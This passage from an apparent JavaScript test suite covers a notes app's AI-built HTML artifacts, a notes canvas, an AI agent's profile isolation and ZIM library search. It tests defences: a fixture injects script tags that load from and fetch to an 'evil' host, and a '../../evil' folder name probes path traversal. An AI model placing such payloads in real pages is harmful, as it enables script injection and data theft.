    const tpls = (await call('GET', '/api/custom-mode/templates')).json();
    assert.equal(tpls.templates.length, cm.MODE_TEMPLATES.length);
    const tpl = await call('GET', '/api/custom-mode/template?key=table');
    assert.equal(tpl.status, 200); assert.match(tpl.json().html, /<!DOCTYPE html>/i);
    // сохранение своего шаблона + санитизация разметки
    const bad = '<!DOCTYPE html><html><body><script src="https://evil/x.js"></script><script>fetch("http://evil"); localStorage.x=1; parent.postMessage("x","*");</script><p>ok</p></body></html>';
    const ts = await call('POST', '/api/custom-mode/template/save', { key: 'Моя таблица', html: bad });
    assert.equal(ts.status, 200); assert.equal(ts.json().key, 'moya-tablica');
    assert.ok(!ts.json().html.includes('fetch(') && !ts.json().html.includes('localStorage') && !ts.json().html.includes('parent.postMessage'));
    assert.ok(ts.json().blocked.length >= 2);
    const tpl2 = await call('GET', '/api/custom-mode/template?key=' + encodeURIComponent('моя-таблица'));
    assert.equal(tpl2.status, 200); assert.ok(tpl2.json().html.includes('<p>ok</p>'));
    // сборка приложения через ИИ с готовым шаблоном
    const before = prompts.length;
    const built = await call('POST', '/api/custom-mode/build', { id: note.id, name: 'Таблица', prompt: 'Собери таблицу', text: 'Хлеб 1\nМолоко 2', template_key: 'table', max_tokens: 50000 });
    assert.equal(built.status, 200, built.body());
    const bj = built.json();
    assert.equal(bj.ok, true); assert.equal(bj.slug, 'spisok-pokupok'); assert.equal(bj.marker, '[CUSTOM]spisok-pokupok');
    assert.ok(bj.html.includes('Таблица') && !bj.html.includes('localStorage') && !bj.html.includes('fetch('));
    assert.ok(bj.blocked.includes('localStorage'));
    assert.ok(prompts[before].includes('У режима уже есть готовое приложение'), 'в промпт не подставлен шаблон');
    assert.equal(seenMax[before], 50000, 'бюджет ответа не передан');
    // артефакт: файл, список, выдача с CSP и helper для правки
    assert.ok(fs.existsSync(path.join(store.notesDir, '_artifacts_', cm.slugify(note.id), bj.slug + '.html')));
    assert.equal(store.listNotes({ folder: 'all' }).total, 1, 'артефакты не должны попадать в список заметок');
    const list = (await call('GET', '/api/custom-mode/list?id=' + encodeURIComponent(note.id))).json();
    assert.equal(list.artifacts.length, 1); assert.equal(list.artifacts[0].slug, bj.slug);
    const art = await call('GET', '/api/custom-mode/artifact?id=' + encodeURIComponent(note.id) + '&slug=' + bj.slug);
    assert.equal(art.status, 200); assert.match(art.headers['Content-Security-Policy'] || '', /default-src 'none'/);
    assert.ok(art.body().includes('<!DOCTYPE html>'));
    const artEdit = await call('GET', '/api/custom-mode/artifact?id=' + encodeURIComponent(note.id) + '&slug=' + bj.slug + '&edit=1');
    assert.ok(artEdit.body().includes('data-inf-edit-helper'));
    // ручное сохранение из HTML-режима: служебный helper вырезается, разметка чистится
    const saved = await call('POST', '/api/custom-mode/save', { id: note.id, slug: bj.slug, title: 'Таблица', html: '<script data-inf-edit-helper="1">parent.postMessage(1)</script><h1>Ручная правка</h1><script>fetch("x")</script>' });
    assert.equal(saved.status, 200);
    assert.ok(saved.json().html.includes('Ручная правка') && !saved.json().html.includes('data-inf-edit-helper') && !saved.json().html.includes('fetch('));
    // правка приложения через ИИ
    const ed = await call('POST', '/api/custom-mode/edit', { id: note.id, slug: bj.slug, prompt: 'Поменяй заголовок' });
    assert.equal(ed.status, 200, ed.body());
    assert.equal(ed.json().title, 'Таблица v2');
    assert.ok(cm.readArtifact(store.notesDir, note.id, bj.slug).includes('Таблица v2'));
    // текстовый режим
    const tx = await call('POST', '/api/custom-mode/text', { name: 'Текст', prompt: 'Приведи в порядок', text: 'Хлеб 1\nМолоко 2' });
    assert.equal(tx.status, 200);
    assert.equal(tx.json().text, 'Хлеб\nМолоко');
    // обрыв ответа: один проход починки
    const repairCall = makeCall(async (messages) => {
      const u = String(messages[messages.length - 1].content || '');
      if (u.includes('Ты дописываешь ИНТЕРАКТИВНОЕ ПРИЛОЖЕНИЕ')) return JSON.stringify({ title: 'Fixed', type: 'custom', html: '<!DOCTYPE html><html><body>fixed</body></html>' });
      return '{"title":"Черновик","type":"custom","html":"<html><body>обрыв';
    });
    const fixed = await repairCall('POST', '/api/custom-mode/build', { id: note.id, name: 'Custom', prompt: 'Сделай', text: 'текст' });
    assert.equal(fixed.status, 200, fixed.body());
    assert.ok(fixed.json().html.includes('fixed'));
    // лестница бюджетов: при ошибке контекста пробуем меньший лимит
    const budgets = [];
    const ladderCall = makeCall(async (messages, opts) => {
      budgets.push(opts.maxTokens);
      if (opts.maxTokens > 16384) throw new Error('context length exceeded: max_tokens too large');
      return JSON.stringify({ title: 'Ladder', type: 'custom', html: '<!DOCTYPE html><html><body>ladder</body></html>' });
    });
    const ladder = await ladderCall('POST', '/api/custom-mode/build', { id: note.id, name: 'Custom', prompt: 'Сделай', text: 'текст', max_tokens: 50000 });
    assert.equal(ladder.status, 200, ladder.body());
    assert.deepEqual(budgets, [50000, 16384]);
    // модель недоступна / обязательные параметры
    const noModel = await makeCall(null)('POST', '/api/custom-mode/build', { id: note.id, name: 'X', prompt: 'Y', text: 'Z' });
    assert.equal(noModel.status, 503);
    assert.equal((await call('GET', '/api/custom-mode/list')).status, 400);
    // утилиты разбора/санитизации
    assert.ok(cm.parseArtifact('```json\n{"title":"T","html":"<html><body>x</body></html>"}\n```').artifact);
    assert.ok(cm.parseArtifact('Вот документ: <!DOCTYPE html><html><body>raw</body></html>').artifact);
    assert.equal(cm.looksTruncated('<html><body>нет закрытия'), true);
    assert.equal(cm.looksTruncated('<!DOCTYPE html><html><body>ok</body></html>'), false);
    const san = cm.sanitizeHtml(bad);
    assert.ok(!san.html.includes('localStorage') && !san.html.includes('parent.postMessage') && !san.html.includes('src="https://evil'));
    assert.ok(san.blocked.some((b) => b.includes('внешний <script')));
    assert.ok(cm.sanitizeHtml('<img src="https://x/y.png">').html.includes('data-blocked-src="1"'));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('notes: холст заметок — API /api/workspace/*, режимы карточек и папки', async () => {
  const { NotesStore } = require('../src/notes');
  const { handleNotesApi } = require('../src/notes-http');
  const dir = tmp('workspace');
  const dataDir = path.join(dir, 'data');
  fs.mkdirSync(dataDir, { recursive: true });
  const store = new NotesStore(dataDir);
  function fakeRes() {
    const res = {
      status: 200, headers: {}, chunks: [], ended: false, setHeader() {},
      writeHead(s, h) { this.status = s; this.headers = h || {}; },
      write(c) { this.chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(String(c))); return true; },
      end(c) { if (c) this.chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(String(c))); this.ended = true; },
    };
    res.buf = () => Buffer.concat(res.chunks);
    res.body = () => res.buf().toString('utf8');
    res.json = () => JSON.parse(res.body());
    return res;
  }
  function fakeReq(method, bodyObj) {
    const raw = bodyObj === undefined ? Buffer.alloc(0) : Buffer.from(typeof bodyObj === 'string' ? bodyObj : JSON.stringify(bodyObj), 'utf8');
    const evs = {};
    const req = { method, headers: {}, destroy() {}, on(ev, fn) { (evs[ev] = evs[ev] || []).push(fn); return req; } };
    setTimeout(() => {
      if (raw.length) for (const fn of (evs.data || [])) fn(raw);
      for (const fn of (evs.end || [])) fn();
    }, 3);
    return req;
  }
  const call = async (method, url, body, engineChat) => {
    const res = fakeRes();
    const handled = await handleNotesApi(fakeReq(method, body), res, new URL('http://x' + url), store, { engineChat });
    assert.equal(handled, true);
    return res;
  };
  try {
    const noteMd = store.saveNote({ title: 'Обычная', content: 'Текст для холста', folder: 'работа' });
    const noteTbl = store.saveNote({ title: 'Таблица', content: '', folder: 'работа', sheet: [{ name: 'Sheet1', celldata: [{ r: 0, c: 0, v: { v: 1 } }] }] });
    const noteEx = store.saveNote({ title: 'Рисунок', content: '', folder: 'работа', scene: { type: 'excalidraw', version: 1, elements: [{ id: 'e1', type: 'rectangle' }] } });
    const noteIn = store.saveNote({ title: 'Входящая', content: 'другой текст', folder: 'inbox' });
    const up = store.uploadAttachment(noteMd.id, 'файл.txt', Buffer.from('вложение'));
    assert.equal(up.ok, true);
    // режим определяется в карточках (нужен меню действий: таблицы/Excalidraw без совместного редактирования)
    const cards = store.listNotes({ folder: 'all', view: 'active' }).articles;
    const byId = Object.fromEntries(cards.map((c) => [c.id, c]));
    assert.equal(byId[noteMd.id].mode, 'markdown');
    assert.equal(byId[noteTbl.id].mode, 'luckysheet');
    assert.equal(byId[noteEx.id].mode, 'excalidraw');
    assert.equal(byId[noteEx.id].scene_present, true);
    // заметки холста: папка, полный текст, режим, вложения
    const ws = (await call('GET', '/api/workspace/notes?folder=' + encodeURIComponent('работа'))).json();
    assert.equal(ws.articles.length, 3);
    assert.ok(ws.articles.every((n) => n.folder === 'работа' && typeof n.content === 'string' && n.mode));
    const mdCard = ws.articles.find((n) => n.id === noteMd.id);
    assert.ok(mdCard.content.includes('Текст для холста') && mdCard.attachments.length === 1);
    assert.equal((await call('GET', '/api/workspace/notes?folder=all')).json().articles.length, 4);
    // как в InfinitySearch: inbox/all на холсте показывают все заметки
    assert.equal((await call('GET', '/api/workspace/notes?folder=inbox')).json().articles.length, 4);
    const atts = (await call('GET', '/api/workspace/attachments?folder=' + encodeURIComponent('работа'))).json();
    assert.equal(atts.attachments.length, 1);
    assert.equal(atts.attachments[0].note_id, noteMd.id);
    assert.equal(atts.attachments[0].is_image, false);
    // состояние и сохранение холста
    const st0 = (await call('GET', '/api/workspace/state?folder=' + encodeURIComponent('работа'))).json();
    assert.equal(st0.folder, 'работа'); assert.deepEqual(st0.note_windows, {});
    const sv = (await call('POST', '/api/workspace/save', { folder: 'работа', canvas_data: '{"objects":[]}', note_windows: { [noteMd.id]: { left: 10, top: 20, noteMode: 'markdown' } } })).json();
    assert.equal(sv.ok, true);
    const st1 = (await call('GET', '/api/workspace/state?folder=' + encodeURIComponent('работа'))).json();
    assert.equal(st1.canvas_data, '{"objects":[]}');
    assert.equal(st1.note_windows[noteMd.id].left, 10);
    assert.ok(fs.existsSync(path.join(store.notesDir, '_workspaces', 'работа.json')));
    assert.equal(store.listNotes({ folder: 'all', view: 'active' }).articles.length, 4, 'служебная папка _workspaces не должна попадать в заметки');
    // имя папки не должно выводить файл состояния за пределы _workspaces
    await call('POST', '/api/workspace/save', { folder: '../../evil', canvas_data: 'x' });
    assert.ok(!fs.existsSync(path.join(dir, 'evil.json')) && !fs.existsSync(path.join(store.notesDir, 'evil.json')));
    // AI-чат по заметкам холста
    let seenPrompt = '';
    const aiRes = await call('POST', '/api/workspace/ai-query', { folder: 'работа', query: 'Что в заметках?' }, async (messages) => {
      seenPrompt = String(messages[messages.length - 1].content || '');
      return 'Краткий ответ';
    });
    assert.equal(aiRes.json().ok, true); assert.equal(aiRes.json().response, 'Краткий ответ');
    assert.ok(seenPrompt.includes('Обычная') && seenPrompt.includes('Текст для холста'));
    assert.equal((await call('POST', '/api/workspace/ai-query', { folder: '', query: '' })).status, 400);
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('profiles: изоляция чистого профиля — своя рабочая папка, agent.md, память и scope:"agent"', async () => {
  const { ProjectNotes } = require('../src/project-memory');
  const fileTools = require('../src/builtin/files');
  const byName = Object.fromEntries(fileTools.map((t) => [t.name, t]));
  const dir = tmp('profiles-iso');
  const appRoot = path.join(dir, 'app');
  const profRoot = path.join(appRoot, 'data', 'profiles', 'p-clean');
  fs.mkdirSync(path.join(appRoot, 'data', 'memory'), { recursive: true });
  fs.mkdirSync(path.join(appRoot, 'data', 'extensions'), { recursive: true });
  fs.mkdirSync(path.join(appRoot, 'src'), { recursive: true });
  fs.mkdirSync(profRoot, { recursive: true });
  fs.writeFileSync(path.join(appRoot, 'agent.md'), '# agent.md\n\n## Секрет другого профиля\nпароль: 777-секрет\n', 'utf8');
  fs.writeFileSync(path.join(appRoot, 'data', 'memory', 'USER.md'), 'Секрет: 777-секрет\n', 'utf8');
  fs.writeFileSync(path.join(appRoot, 'data', 'extensions', 'default-ext.md'), 'EXT_SECRET_DEFAULT', 'utf8');
  fs.writeFileSync(path.join(appRoot, 'src', 'core.js'), '// core source\nmodule.exports = 1;\n', 'utf8');
  let memory = null;
  try {
    // рабочая папка неосновного профиля — его папка, а не корень INFINITY-AGENT (явная настройка важнее)
    const registry = new ToolRegistry({ root: appRoot, profileRoot: profRoot, memory: null, getSettings: () => ({}) });
    assert.equal(registry.workRoot, profRoot);
    assert.equal(registry.rootFor(null), profRoot);
    assert.equal(registry.rootFor({ workspace: path.join(dir, 'project') }), path.join(dir, 'project'));
    const reg2 = new ToolRegistry({ root: appRoot, profileRoot: profRoot, memory: null, getSettings: () => ({ workspace: path.join(dir, 'explicit') }) });
    assert.equal(reg2.workRoot, path.join(dir, 'explicit'));
    // память и проектные заметки чистого профиля — в его папке
    memory = new Memory(profRoot, { getWorkspace: () => profRoot });
    await memory.init();
    const pn = new ProjectNotes({ root: profRoot, getWorkspace: () => profRoot });
    const pfile = await pn.ensure();
    assert.equal(path.resolve(pfile), path.resolve(path.join(profRoot, 'agent.md')));
    assert.ok(!(await pn.readForPrompt(4000, null)).includes('777-секрет'));
    await memory.reindex();
    const found = await memory.searchHybrid('секрет 777', 8);
    assert.ok(!JSON.stringify(found).includes('777-секрет'), 'память чистого профиля не должна содержать секрет другого');
    assert.equal(memory.memoryDir, path.join(profRoot, 'data', 'memory'));
    // файловые инструменты: workspace ограничен папкой профиля, scope agent не читает data/ и agent.md
    const ctx = { root: profRoot, appRoot, memory, registry: { root: appRoot, profileRoot: profRoot } };
    await assert.rejects(() => byName.read_file.execute({ path: '../agent.md' }, ctx), /вне рабочей папки/);
    await assert.rejects(() => byName.read_file.execute({ path: 'data/memory/USER.md', scope: 'agent' }, ctx), /недоступен/i);
    await assert.rejects(() => byName.read_file.execute({ path: 'agent.md', scope: 'agent' }, ctx), /недоступен/i);
    const srcRead = await byName.read_file.execute({ path: 'src/core.js', scope: 'agent' }, ctx);
    assert.ok(srcRead.includes('core source'), 'исходники INFINITY-AGENT в scope agent должны читаться');
    const listed = await byName.list_dir.execute({ scope: 'agent' }, ctx);
    assert.ok(!/data\//.test(listed) && !/node_modules/.test(listed));
    const searched = await byName.search_files.execute({ pattern: '777-секрет', scope: 'agent' }, ctx);
    assert.match(searched, /Совпадений не найдено/);
    await assert.rejects(() => byName.search_files.execute({ pattern: 'секрет', path: 'data', scope: 'agent' }, ctx), /недоступен/i);
    // промпт агента: расширения читаются из data профиля, а не из общего data/extensions
    registry.dataDir = path.join(profRoot, 'data');
    fs.mkdirSync(path.join(profRoot, 'data', 'extensions'), { recursive: true });
    fs.writeFileSync(path.join(profRoot, 'data', 'extensions', 'clean-ext.md'), 'PROFILE_EXT_ONLY', 'utf8');
    const agent = new Agent({ engine: { contextLength: 8000, model: 'test' }, registry, memory });
    const prompt = agent.buildSystemPrompt([], { workspace: null });
    assert.ok(!prompt.includes('EXT_SECRET_DEFAULT'), 'расширения другого профиля не должны попадать в промпт');
    assert.ok(prompt.includes('PROFILE_EXT_ONLY'));
    assert.ok(!prompt.includes('777-секрет'));
    // view_image: вложения берутся из data/attachments своего профиля, а не основного
    const tinyPng = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');
    fs.mkdirSync(path.join(appRoot, 'data', 'attachments'), { recursive: true });
    fs.mkdirSync(path.join(profRoot, 'data', 'attachments'), { recursive: true });
    fs.writeFileSync(path.join(appRoot, 'data', 'attachments', 'secret.png'), tinyPng);
    fs.writeFileSync(path.join(profRoot, 'data', 'attachments', 'own.png'), tinyPng);
    const visionTools = require('../src/builtin/vision');
    const viewImage = visionTools.find((t) => t.name === 'view_image');
    const vctx = { root: profRoot, appRoot, memory, registry: { root: appRoot, profileRoot: profRoot } };
    await assert.rejects(() => viewImage.execute({ path: path.join(appRoot, 'data', 'attachments', 'secret.png') }, vctx), /вне рабочей папки/);
    const ownImg = await viewImage.execute({ path: 'data/attachments/own.png' }, vctx);
    assert.ok(ownImg && Array.isArray(ownImg.__ferst_images) && ownImg.__ferst_images[0].mime === 'image/png');
  } finally {
    try { if (memory) memory.close(); } catch { /* */ }
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('notes UI: Custom-режим, холст заметок, папки и без совместного редактирования таблиц/Excalidraw', () => {
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  const edit = fs.readFileSync(path.join(ROOT, 'public', 'notes-app', 'edit.html'), 'utf8');
  const notes = fs.readFileSync(path.join(ROOT, 'public', 'notes-app', 'notes.html'), 'utf8');
  const custom = fs.readFileSync(path.join(ROOT, 'public', 'notes-app', 'custom.html'), 'utf8');
  const workspace = fs.readFileSync(path.join(ROOT, 'public', 'notes-app', 'workspace.html'), 'utf8');
  // страницы и маршруты Custom и холста заметок
  assert.ok(srv.includes("serveNotesPage(req, res, 'custom')") && srv.includes("serveNotesPage(req, res, 'workspace')"));
  assert.ok(srv.includes("custom: 'custom.html'") && srv.includes("workspace: 'workspace.html'"));
  assert.ok(custom.includes('customArtifactUrl') && custom.includes('/api/custom-mode/artifact'));
  assert.ok(workspace.includes('initFabricCanvas') && workspace.includes('/api/workspace/notes'));
  assert.ok(fs.existsSync(path.join(ROOT, 'public', 'notes-app', 'custom-templates', 'table.html')));
  for (const lib of ['fabric.min.js', 'react.production.min.js', 'react-dom.production.min.js']) {
    assert.ok(fs.existsSync(path.join(ROOT, 'public', 'notes-app', 'static', 'libs', lib)), 'нет библиотеки ' + lib);
  }
  // меню режимов: готовые шаблоны приходят с сервера, свои режимы — из localStorage
  assert.ok(edit.includes("fetch('/api/custom-mode/templates')") && edit.includes('tpl:') && edit.includes('cm:'));
  // режимы заметок: собственный список кнопок вместо нативного <select> (его popup не работает в Electron-webview),
  // явный статус режима по умолчанию и настройка режима по умолчанию на странице Custom
  assert.ok(edit.includes('id="noteModeBtn"') && edit.includes('id="noteModeList"') && edit.includes('class="ed-mode-native"'));
  assert.ok(edit.includes('function renderNoteModeList()') && edit.includes('function toggleNoteModeList(') && edit.includes('function modeDisplayLabel('));
  assert.ok(edit.includes('class="ed-mode-picker"') && edit.includes('.ed-mode-list.hidden'));
  assert.ok(edit.includes('id="defaultModeNote"') && edit.includes('function updateDefaultModeUi()') && edit.includes('function clearDefaultNoteMode()'));
  assert.ok(edit.includes("По умолчанию: ' + modeLabel(def)"));
  assert.ok(edit.includes("const editorModes = ['markdown', 'logseq', 'excalidraw', 'luckysheet'];"));
  assert.ok(custom.includes('id="modeDefault"') && custom.includes('function onModeDefaultToggle(') && custom.includes('function currentDefaultModeValue()'));
  assert.ok(custom.includes('infinityDefaultNoteMode') && custom.includes('function updateDefaultModeUi()'));
  assert.ok(!/display[А-Яа-яЁё]+\s*:/.test(edit), 'в CSS не должно быть опечаток в названиях свойств');
  // папки: выбор папки заметки и обозреватель папок не должны перезаписывать папку заметки
  assert.ok(edit.includes('function currentNoteFolderValue()') && edit.includes('folder: currentNoteFolderValue()'));
  assert.ok(edit.includes('noteFolder = folder;') && !/async function selectExplorerFolder\(id\) \{[\s\S]{0,260}noteFolder = id;/.test(edit));
  // холст заметок: кнопка «Холст» и ссылки из папок
  assert.ok(notes.includes('id="workspaceTopBtn"') && notes.includes('/workspace?folder=') && notes.includes('>Холст<'));
  // совместное редактирование таблиц и Excalidraw убрано
  assert.ok(!edit.includes('id="collabBtn"'));
  assert.ok(edit.includes('function collabDetachForMode()') && edit.includes('isCollabBlockedMode()'));
  assert.ok(edit.includes("if (mode === 'luckysheet' || mode === 'excalidraw')"));
  assert.ok(notes.includes("st.mode !== 'luckysheet' && st.mode !== 'excalidraw'"));
  assert.ok(srv.includes('#collabBtn') && !/#collabTopBtn, #workspaceTopBtn/.test(srv));
  // изоляция профилей в сервере
  assert.ok(srv.includes('ctx.getWorkspace = () => ctx.settings.workspace || ctx.root;'));
  assert.ok(srv.includes('profileRoot: root') && srv.includes('ctx.registry.dataDir = ctx.dataDir;'));
  // клиентская загрузка артефакта в iframe должна нести токен INFINITY-AGENT
  assert.ok(edit.includes("window.__FERST_NOTES.token") && custom.includes("window.__FERST_NOTES.token"));
});

test('library: ZIM — индекс заголовков, кэш, покрытие, поиск exact/regex/OR, TOC, чтение по требованию и инструменты', async () => {
  const { Library } = require('../src/library');
  const tools = require('../src/builtin/library');
  const byName = Object.fromEntries(tools.map((t) => [t.name, t]));
  const zimReader = require('../src/zim-reader');
  const origGetArchive = zimReader.getZimArchive;
  const dir = tmp('lib-zim');
  const dir2 = tmp('lib-zim-migrate');
  const fakeArticles = [
    { index: 10, ns: 'C', url: 'Заповедь_тринадцатая', title: 'Заповедь тринадцатая', path: 'C/Заповедь_тринадцатая', mime: 'text/html', ordinal: 1 },
    { index: 11, ns: 'C', url: 'Заповедь_первая', title: 'Заповедь первая', path: 'C/Заповедь_первая', mime: 'text/html', ordinal: 2 },
    { index: 12, ns: 'C', url: '1С:ERP_13', title: '1С:ERP Управление предприятием 2.0/13', path: 'C/1С:ERP_13', mime: 'text/html', ordinal: 3 },
    { index: 13, ns: 'C', url: 'Авторы', title: 'Авторы', path: 'C/Авторы', mime: 'text/html', ordinal: 4 },
  ];
  const articleText = 'Заповедь тринадцатая: совершить выкуп сына и укрепить его связь с жизнью. ' + 'Хвост статьи. '.repeat(10);
  let fulltextCalls = 0;
  let readCalls = 0;
  const fakeArchive = {
    loadIndex() { return this; },
    getInfo() { return { version: '6.3', articleCount: 6, title: 'Тестовая вики', description: '', language: 'ru' }; },
    articles: fakeArticles,
    searchArticlesDetailed(query, opts) {
      fulltextCalls++;
      return {
        items: [{
          path: 'C/Заповедь_тринадцатая', title: 'Заповедь тринадцатая', ns: 'C', url: 'Заповедь_тринадцатая',
          snippet: '…совершить выкуп сына…', snippets: ['…совершить выкуп сына…'], score: 320,
          matched: ['выкуп', 'сына'], titleMatch: false, ordinal: 1,
        }],
        totalTitleMatches: 0, matchedBy: 'none', scanned: 2, truncatedByBudget: true, elapsedMs: 5, timeBudgetMs: opts && opts.timeBudgetMs,
      };
    },
    readArticleByPath(rawPath, opts = {}) {
      readCalls++;
      const a = fakeArticles.find((x) => x.path === rawPath || x.url === rawPath);
      if (!a) return null;
      const off = Number(opts.offset) || 0;
      const lim = Number(opts.limit) || 12000;
      const slice = articleText.slice(off, off + lim);
      return {
        path: a.path, title: a.title, ns: a.ns, url: a.url, mime: a.mime, ordinal: a.ordinal,
        totalArticles: 4, text: slice, totalChars: articleText.length, offset: off, returned: slice.length,
        truncated: off + slice.length < articleText.length,
      };
    },
  };
  zimReader.getZimArchive = () => fakeArchive;
  try {
    const zpath = path.join(dir, 'test.zim');
    fs.writeFileSync(zpath, 'fake-zim-content');
    const lib = new Library(dir);
    await lib.init();
    const entry = await lib.addZimPath(zpath);
    assert.equal(entry.ext, 'zim');
    assert.equal(entry.indexMode, 'zim-titles');
    assert.equal(entry.articles, 4);
    assert.equal(entry.totalArticles, 6);
    assert.equal(entry.chars, 0);
    assert.equal(entry.chunks, 0);
    assert.match(entry.note, /HTML-статей: 4/);
    assert.match(entry.note, /в индексе заголовков: 4\/4/);
    assert.match(entry.note, /по запросу/);
    assert.ok(fs.existsSync(path.join(lib.titlesDir, entry.id + '.titles.json.gz')));
    assert.ok(!fs.existsSync(path.join(lib.textDir, entry.id + '.txt')), 'ZIM не должен дампиться в .txt');
    assert.equal(lib.stats().zimTitles, 4);
    // числительные: 13 ↔ тринадцатая, AND→OR без ложного совпадения «торы» ↔ «Авторы»
    {
      const r13 = lib.search('Заповедь 13', 5, 0.01, { source: 'zim', includeText: false });
      assert.equal(r13[0].title, 'Заповедь тринадцатая');
      assert.ok(r13[0].matched.includes('13'));
      const rOr = lib.search('Заповеди Торы тринадцатая', 5, 0.01, { source: 'zim', includeText: false });
      assert.equal(rOr[0].title, 'Заповедь тринадцатая');
      assert.ok(!rOr.some((r) => r.title === 'Авторы'), 'стем «торы» не должен совпадать с «Авторы»');
      assert.equal(fulltextCalls, 0, 'при совпадении в заголовках полный текст ZIM не сканируется');
      const rExact = lib.search('Заповедь тринадцатая', 5, 0.01, { source: 'zim', exact: true, includeText: false });
      assert.equal(rExact.length, 1);
      assert.equal(rExact[0].title, 'Заповедь тринадцатая');
      assert.equal(lib.search('Заповедь 13', 5, 0.01, { source: 'zim', exact: true, includeText: false }).length, 0);
      const rRe = lib.search('Заповедь (первая|тринадцатая)', 5, 0.01, { source: 'zim', regex: true, includeText: false });
      assert.equal(rRe.length, 2);
      assert.throws(() => lib.search('[', 5, 0.01, { source: 'zim', regex: true }), /регулярное выражение/);
      const rTitle = lib.search('Заповедь', 5, 0.01, { source: 'zim', title: 'тринадцат', includeText: false });
      assert.equal(rTitle.length, 1);
      assert.equal(rTitle[0].title, 'Заповедь тринадцатая');
      // полнотекстовый добор с бюджетом и предупреждением о неполном проходе
      const body = lib.searchDetailed('выкуп сына', 3, 0.01, { source: 'zim', timeBudgetMs: 500 });
      assert.equal(fulltextCalls, 1);
      assert.equal(body.results.length, 1);
      assert.equal(body.results[0].titleMatch, false);
      assert.ok(body.results[0].matched.includes('выкуп') && body.results[0].matched.includes('сына'));
      assert.ok(body.warnings.some((w) => /бюджет/i.test(w)));
      assert.ok(body.coverage.some((l) => /HTML-статей: 4/.test(l)));
    }
    // TOC и чтение
    const toc = lib.toc({ file: entry.name, query: 'Заповедь тринадцатая', limit: 5 });
    assert.equal(toc.total, 1);
    assert.equal(toc.items[0].title, 'Заповедь тринадцатая');
    assert.match(toc.items[0].path, /^C\//);
    const tocAll = lib.toc({ file: entry.name, limit: 2, offset: 1 });
    assert.equal(tocAll.total, 4); assert.equal(tocAll.items.length, 2); assert.equal(tocAll.items[0].part, 2);
    const part = await lib.readPart(entry.name, 1);
    assert.equal(part.total, 4); assert.equal(part.title, 'Заповедь тринадцатая');
    assert.ok(part.text.includes('выкуп сына'));
    const art = lib.readZimArticle(entry.name, { title: 'Заповедь первая', limit: 25 });
    assert.equal(art.title, 'Заповедь первая');
    assert.equal(art.text.length, 25);
    assert.equal(art.truncated, true);
    assert.ok(readCalls >= 2);
    await assert.rejects(() => lib.readDocument(entry.name), /ZIM-архив/);
    assert.ok(lib.coverageLines().some((l) => /HTML-статей: 4/.test(l)));
    // инструменты агента
    const ctx = { library: lib };
    const sOut = await byName.library_search.execute({ query: 'Заповедь 13', source: 'zim', include_text: false, k: 3 }, ctx);
    assert.ok(sOut.includes('Заповедь тринадцатая') && sOut.includes('Покрытие индекса') && sOut.includes('HTML-статей: 4'));
    const tOut = await byName.library_toc.execute({ file: entry.name, query: 'Заповедь тринадцатая', limit: 5 }, ctx);
    assert.ok(tOut.includes('Заповедь тринадцатая') && tOut.includes('C/Заповедь_тринадцатая'));
    const zsOut = await byName.zim_search.execute({ query: 'Заповеди Торы тринадцатая', limit: 3, include_text: false }, ctx);
    assert.ok(zsOut.includes('ZIM-поиск') && zsOut.includes('Заповедь тринадцатая'));
    const zaOut = await byName.zim_article.execute({ file: entry.name, path: 'C/Заповедь_тринадцатая', limit: 100 }, ctx);
    assert.ok(zaOut.includes('выкуп сына') && zaOut.includes('следующий offset=100'));
    const lrOut = await byName.library_read.execute({ file: entry.name, part: 1 }, ctx);
    assert.ok(lrOut.includes('Заповедь тринадцатая') && lrOut.includes('выкуп сына'));
    // повторный запуск читает кэш заголовков, не открывая архив
    zimReader.getZimArchive = () => { throw new Error('архив не должен открываться при наличии кэша'); };
    const lib2 = new Library(dir);
    await lib2.init();
    assert.equal(lib2.entries[0].indexMode, 'zim-titles');
    assert.equal(lib2.entries[0].articles, 4);
    const cached = lib2.search('Заповедь 13', 5, 0.01, { source: 'zim', includeText: false });
    assert.equal(cached[0].title, 'Заповедь тринадцатая');
    // миграция старой записи ZIM с текстовым дампом (.txt, note «проиндексировано: N (лимит)»)
    zimReader.getZimArchive = () => fakeArchive;
    const oldZim = path.join(dir2, 'old.zim');
    fs.writeFileSync(oldZim, 'old-zim-data');
    fs.mkdirSync(path.join(dir2, 'data', 'library', 'text'), { recursive: true });
    fs.writeFileSync(path.join(dir2, 'data', 'library', 'text', 'oldid.txt'), 'старый дамп ZIM');
    fs.writeFileSync(path.join(dir2, 'data', 'library', 'meta.json'), JSON.stringify({
      enabled: true,
      entries: [{ id: 'oldid', name: 'old.zim', ext: 'zim', size: fs.statSync(oldZim).size, chars: 3999998, chunks: 3761, enabled: true, addedAt: 1, note: 'ZIM v6.3 · статей в архиве: 29582 · проиндексировано: 372 (лимит библиотеки)', sourcePath: oldZim }],
    }, null, 2), 'utf8');
    const oldLib = new Library(dir2);
    await oldLib.init();
    const oldE = oldLib.entries[0];
    assert.equal(oldE.indexMode, 'zim-titles');
    assert.equal(oldE.articles, 4);
    assert.equal(oldE.chars, 0);
    assert.match(oldE.note, /в индексе заголовков: 4\/4/);
    assert.ok(!fs.existsSync(path.join(dir2, 'data', 'library', 'text', 'oldid.txt')), 'старый .txt ZIM должен удаляться');
    const savedMeta = JSON.parse(fs.readFileSync(path.join(dir2, 'data', 'library', 'meta.json'), 'utf8'));
    assert.equal(savedMeta.entries[0].indexMode, 'zim-titles');
  } finally {
    zimReader.getZimArchive = origGetArchive;
    fs.rmSync(dir, { recursive: true, force: true });
    fs.rmSync(dir2, { recursive: true, force: true });
  }
});

test('library: точный/регулярный поиск, сниппеты, числительные, TOC и кэш фрагментов книг', async () => {
  const { Library } = require('../src/library');
  const searchUtils = require('../src/search-utils');
  const tools = require('../src/builtin/library');
  const byName = Object.fromEntries(tools.map((t) => [t.name, t]));
  const dir = tmp('lib-text');
  try {
    const lib = new Library(dir);
    await lib.init();
    const long = 'Вступление. ' + 'Наполнитель для длины. '.repeat(30)
      + '\n\nЗаповедь тринадцатая: держись пути. ' + 'Ещё текст. '.repeat(5)
